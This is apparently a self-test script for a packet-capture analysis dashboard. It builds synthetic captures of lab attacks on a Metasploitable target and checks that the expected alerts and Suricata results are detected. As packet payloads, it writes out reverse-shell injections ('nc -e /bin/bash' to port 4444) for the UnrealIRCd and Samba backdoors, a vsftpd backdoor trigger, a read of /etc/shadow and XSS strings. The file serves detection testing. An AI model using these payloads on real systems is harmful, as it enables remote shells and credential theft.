// Self-check: builds a synthetic capture of the lab 01-03 attacks (as pcap and pcapng) and checks what analyze.js finds.
//   node dashboard/test.js              run the checks
//   node dashboard/test.js out.pcap     also write the synthetic lab capture to out.pcap
//   node dashboard/test.js lab.pcap home.pcap   and the synthetic home capture (Domains panel) to home.pcap
const assert = require('assert');
const fs = require('fs');
const { analyze, readEve } = require('./analyze.js');

const KALI = [192, 168, 226, 128], META = [192, 168, 226, 129], HOST = [192, 168, 226, 1];
const FIN = 1, SYN = 2, RST = 4, PSH = 8, ACK = 16;
const u16 = (n) => [n >> 8 & 255, n & 255];
const u32 = (n) => [n >>> 24 & 255, n >>> 16 & 255, n >>> 8 & 255, n & 255];
const raw = (d) => (typeof d === 'string' ? [...Buffer.from(d, 'latin1')] : [...d]);
const pad = (f) => (f.length < 60 ? Buffer.concat([f, Buffer.alloc(60 - f.length)]) : f); // Ethernet minimum frame

const MAC_A = [0, 0x0c, 0x29, 0, 0, 1], MAC_B = [0, 0x0c, 0x29, 0, 0, 2];
const frame = (src, dst, proto, l4) =>
  pad(Buffer.from([...MAC_B, ...MAC_A, 0x08, 0x00, 0x45, 0, ...u16(20 + l4.length), 0, 0, 0x40, 0, 64, proto, 0, 0, ...src, ...dst, ...l4]));
const tcp = (src, sp, dst, dp, flags, data = '', seq = 0, ack = 0) =>
  frame(src, dst, 6, [...u16(sp), ...u16(dp), ...u32(seq), ...u32(ack), 0x50, flags, 0xff, 0xff, 0, 0, 0, 0, ...raw(data)]);
const udp = (src, sp, dst, dp, data) => frame(src, dst, 17, [...u16(sp), ...u16(dp), ...u16(8 + data.length), 0, 0, ...raw(data)]);

const pkts = [];
let t = 1764400000;
const add = (buf, dt = 0.01) => { t += dt; pkts.push({ t, buf }); };
// exchange: [[clientToServer, data], ...]. Real seq/ack numbers, so IDS stream engines (Suricata) accept the sessions.
function session(c, cp, s, sp, exchange) {
  let cs = 1000, ss = 5000;
  add(tcp(c, cp, s, sp, SYN, '', cs++)); add(tcp(s, sp, c, cp, SYN | ACK, '', ss++, cs)); add(tcp(c, cp, s, sp, ACK, '', cs, ss));
  for (const [up, data] of exchange) {
    if (up) { add(tcp(c, cp, s, sp, PSH | ACK, data, cs, ss)); cs += raw(data).length; }
    else { add(tcp(s, sp, c, cp, PSH | ACK, data, ss, cs)); ss += raw(data).length; }
  }
  add(tcp(c, cp, s, sp, FIN | ACK, '', cs++, ss)); add(tcp(s, sp, c, cp, FIN | ACK, '', ss++, cs)); add(tcp(c, cp, s, sp, ACK, '', cs, ss));
}

// Recon: SYN scan of 30 ports; the Metasploitable services answer, the rest refuse.
const OPEN = [21, 22, 23, 25, 80, 139, 445, 3306, 6667, 8180];
for (const port of [...Array(20).keys()].map((i) => i + 1).concat(OPEN)) {
  const open = OPEN.includes(port);
  add(tcp(KALI, 40000, META, port, SYN, '', 1000), 0.001);
  add(tcp(META, port, KALI, 40000, open ? SYN | ACK : RST | ACK, '', open ? 5000 : 0, 1001), 0.001);
}
// Lab 01: vsftpd backdoor trigger, then the root shell it opens on 6200.
session(KALI, 41000, META, 21, [[0, '220 (vsFTPd 2.3.4)\r\n'], [1, 'USER hacker:)\r\n'], [0, '331 Please specify the password.\r\n'], [1, 'PASS anything\r\n']]);
session(KALI, 41001, META, 6200, [[1, 'id\n'], [0, 'uid=0(root) gid=0(root)\n'], [1, 'cat /etc/shadow\n'], [0, 'root:$1$abcdefgh$0123456789abcdefghijkl:14747:0:99999:7:::\n']]);
// Lab 02: UnrealIRCd backdoor, then the reverse shell from the target back to Kali:4444.
session(KALI, 41002, META, 6667, [[1, 'AB; nc -e /bin/bash 192.168.226.128 4444\n']]);
session(META, 38591, KALI, 4444, [[0, 'id\n'], [1, 'uid=0(root) gid=0(root)\n']]);
// Lab 03: Samba usermap_script, the injected username in an SMB session setup (ASCII, as Metasploit sends it).
const SMB_SETUP = [0xff, 0x53, 0x4d, 0x42, 0x73];
session(KALI, 41003, META, 445, [[1, [...SMB_SETUP, ...Buffer.from('/=`nohup nc -e /bin/sh 192.168.226.128 4444`\0', 'latin1')]]]);
// Background: DNS, ARP, ping, telnet login, and HTTP carrying markup the dashboard must escape.
add(udp(KALI, 53000, HOST, 53, 'example query'));
add(pad(Buffer.from([255, 255, 255, 255, 255, 255, ...MAC_A, 0x08, 0x06, 0, 1, 0x08, 0, 6, 4, 0, 1, ...MAC_A, ...KALI, 0, 0, 0, 0, 0, 0, ...META])));
add(frame(KALI, META, 1, [8, 0, 0, 0, 0, 1, 0, 1, ...raw('ping')]));
session(KALI, 41005, META, 23, [[0, 'metasploitable login: '], [1, 'msfadmin\r\n']]);
session(KALI, 41004, META, 80, [[1, 'GET /<img src=x onerror=alert(1)> HTTP/1.1\r\nHost: meta\r\n\r\n'], [0, 'HTTP/1.1 404 Not Found\r\n\r\n<script>alert(2)</script>']]);

function pcap(list) { // classic pcap, little-endian, microsecond timestamps
  const parts = [Buffer.from([0xd4, 0xc3, 0xb2, 0xa1, 2, 0, 4, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0xff, 0xff, 0, 0, 1, 0, 0, 0])];
  for (const { t: ts, buf } of list) {
    const h = Buffer.alloc(16), sec = Math.floor(ts);
    h.writeUInt32LE(sec, 0); h.writeUInt32LE(Math.round((ts - sec) * 1e6), 4); h.writeUInt32LE(buf.length, 8); h.writeUInt32LE(buf.length, 12);
    parts.push(h, buf);
  }
  return Buffer.concat(parts);
}

function pcapng(list) { // pcapng with a nanosecond-resolution interface, to exercise if_tsresol
  const block = (type, body) => {
    const len = 12 + body.length + ((4 - body.length % 4) % 4), b = Buffer.alloc(len);
    b.writeUInt32LE(type, 0); b.writeUInt32LE(len, 4); body.copy(b, 8); b.writeUInt32LE(len, len - 4);
    return b;
  };
  const shb = Buffer.alloc(16); shb.writeUInt32LE(0x1a2b3c4d, 0); shb.writeUInt16LE(1, 4); shb.writeBigInt64LE(-1n, 8);
  const idb = Buffer.alloc(20); idb.writeUInt16LE(1, 0); idb.writeUInt32LE(0xffff, 4); idb.writeUInt16LE(9, 8); idb.writeUInt16LE(1, 10); idb[12] = 9;
  const parts = [block(0x0a0d0d0a, shb), block(1, idb)];
  for (const { t: ts, buf } of list) {
    const ns = BigInt(Math.round(ts * 1e6)) * 1000n, h = Buffer.alloc(20);
    h.writeUInt32LE(Number(ns >> 32n), 4); h.writeUInt32LE(Number(ns & 0xffffffffn), 8); h.writeUInt32LE(buf.length, 12); h.writeUInt32LE(buf.length, 16);
    parts.push(block(6, Buffer.concat([h, buf])));
  }
  return Buffer.concat(parts);
}

const results = [analyze(pcap(pkts)), analyze(pcapng(pkts))];
for (const r of results) {
  assert.strictEqual(r.packets, pkts.length);
  assert.strictEqual(r.skipped, 0);
  assert.deepStrictEqual(r.protocols.map((p) => p.name).sort(), ['ARP', 'ICMP', 'TCP', 'UDP']);
  const ids = new Set(r.alerts.map((a) => a.id));
  for (const id of ['scan', 'vsftpd', 'bdshell', 'unreal', 'samba', 'rootout', 'revshell', 'port4444', 'shadow', 'cleartext']) assert(ids.has(id), 'missing alert: ' + id);
  assert.match(r.alerts.find((a) => a.id === 'scan').evidence, /^30 ports probed in [\d.]+s, open: 21, 22, 23, 25, 80, 139, 445, 3306, 6667, 8180$/);
  assert.strictEqual(r.alerts.filter((a) => a.id === 'cleartext').length, 2); // FTP + telnet
  assert(!r.alerts.some((a) => /anything|abcdefgh/.test(a.evidence)), 'passwords and hashes stay out of alerts');
  // Ethernet padding on the empty scan SYNs must not be read as payload.
  assert(r.conversations.filter((c) => c.cport === 40000).every((c) => c.toServer === 0 && c.toClient === 0));
  const shell = r.conversations.find((c) => c.sport === 4444);
  assert.deepStrictEqual([shell.client, shell.server], ['192.168.226.129', '192.168.226.128']); // reverse shell: target dialed out
  const ftp = r.conversations.find((c) => c.sport === 21 && c.cport === 41000);
  assert.deepStrictEqual(ftp.stream.map((s) => s.toServer), [false, true, false, true]);
}
assert.deepStrictEqual(results[0].alerts.map((a) => a.id), results[1].alerts.map((a) => a.id));
assert(Math.abs(results[0].start - results[1].start) < 1e-5);
assert.throws(() => analyze(Buffer.from('definitely not a capture file')), /Not a pcap/);

// Exploiting Samba by hand with smbclient sends the username as UTF-16LE; the dashboard must catch that too.
const sample = pkts.splice(0);
session(KALI, 41006, META, 139, [[1, [...SMB_SETUP, ...Buffer.from('/=`nohup id`', 'utf16le')]]]);
assert(analyze(pcap(pkts)).alerts.some((a) => a.id === 'samba'), 'UTF-16LE Samba username not detected');

// Home traffic for the Domains panel: a DNS lookup and its answer, HTTPS hellos (one split across two segments,
// its server name after a large extension), a non-TLS payload on 443, a reverse lookup, and junk DNS.
pkts.length = 0;
const PHONE = [192, 168, 1, 20], LAPTOP = [192, 168, 1, 30], ROUTER = [192, 168, 1, 1], GH = [140, 82, 112, 3], CDN = [104, 16, 1, 1];
const qname = (n) => [...n.split('.').flatMap((l) => [l.length, ...Buffer.from(l)]), 0];
const dnsQuery = (id, name) => [...u16(id), 1, 0, 0, 1, 0, 0, 0, 0, 0, 0, ...qname(name), 0, 1, 0, 1];
const dnsAnswer = (id, name, ip) => [...u16(id), 0x81, 0x80, 0, 1, 0, 1, 0, 0, 0, 0, ...qname(name), 0, 1, 0, 1, 0xc0, 0x0c, 0, 1, 0, 1, 0, 0, 0, 60, 0, 4, ...ip];
function clientHello(host, padding = 0) {
  const name = [...Buffer.from(host)];
  const exts = [0, 0x15, ...u16(padding), ...Array(padding).fill(0), 0, 0, ...u16(name.length + 5), ...u16(name.length + 3), 0, ...u16(name.length), ...name];
  const body = [3, 3, ...Array(32).fill(7), 0, 0, 2, 0x13, 0x01, 1, 0, ...u16(exts.length), ...exts];
  return [0x16, 3, 1, ...u16(body.length + 4), 1, 0, ...u16(body.length), ...body];
}
add(udp(PHONE, 50000, ROUTER, 53, dnsQuery(1, 'github.com')));
add(udp(ROUTER, 53, PHONE, 50000, dnsAnswer(1, 'github.com', GH)));
add(udp(PHONE, 50006, ROUTER, 53, dnsQuery(2, '3.112.82.140.in-addr.arpa')));
add(udp(LAPTOP, 50004, ROUTER, 53, [0, 1, 2]));
session(PHONE, 50001, GH, 443, [[1, clientHello('github.com')], [0, [0x16, 3, 3, 0, 4, 2, 0, 0, 0]]]);
const big = clientHello('Example.org', 1500);
session(LAPTOP, 50002, CDN, 443, [[1, big.slice(0, 1000)], [1, big.slice(1000)]]);
session(LAPTOP, 50003, CDN, 443, [[1, 'not tls at all']]);
const homePkts = pkts.splice(0);
const home = analyze(pcap(homePkts));
const dom = Object.fromEntries(home.domains.map((d) => [d.domain, d.byDevice]));
const counts = (d, ip) => [dom[d][ip].lookups, dom[d][ip].connections];
assert.deepStrictEqual(Object.keys(dom).sort(), ['example.org', 'github.com']); // no reverse lookup, no crash on junk
assert.deepStrictEqual(counts('github.com', '192.168.1.20'), [1, 1]);
assert.deepStrictEqual(counts('example.org', '192.168.1.30'), [0, 1]); // name read across two segments, lowercased
assert.strictEqual(home.conversations.find((c) => c.cport === 50001).domain, 'github.com');
assert.strictEqual(home.conversations.find((c) => c.cport === 50003).domain, ''); // not TLS, and no DNS answer for that server
assert.strictEqual(results[0].domains.length, 0); // the lab network has no internet

// Suricata alerts: sample-lab.eve.json is real Suricata output for the sample (detections/suricata/test.sh dashboard/sample-lab.pcap).
const eveText = fs.readFileSync(__dirname + '/sample-lab.eve.json', 'utf8');
const eve = readEve(eveText);
assert.strictEqual(eve.skipped, 0);
assert.deepStrictEqual([...new Set(eve.alerts.map((a) => a.sid))].sort(), [1000001, 1000002, 1000003, 1000004, 1000005, 1000006]);
for (const a of eve.alerts) {
  assert(results[0].conversations.some((c) => c.key === a.conv), 'eve alert has no matching conversation: ' + a.title);
  assert(a.ts >= results[0].start && a.ts <= results[0].end, 'eve timestamp outside the capture: ' + a.title);
}
const bd = eve.alerts.find((a) => a.sid === 1000002); // fired on the target's SYN-ACK, but credited to the side that connected
assert.deepStrictEqual([bd.src, bd.dst, bd.attack], ['192.168.226.128', '192.168.226.129:6200', 'T1190']);
// repeats fold into a count; other event types are ignored; a half-written last line is skipped, not fatal
const line = eveText.split('\n')[0];
const folded = readEve([line, line, '{"event_type":"flow"}', '{"timestamp": "2025-11-'].join('\n'));
assert.deepStrictEqual([folded.alerts.length, folded.alerts[0].count, folded.skipped], [1, 2, 1]);

if (process.argv[2]) fs.writeFileSync(process.argv[2], pcap(sample));
if (process.argv[3]) fs.writeFileSync(process.argv[3], pcap(homePkts));
console.log(`ok: ${results[0].packets} packets, ${results[0].alerts.length} alerts`);
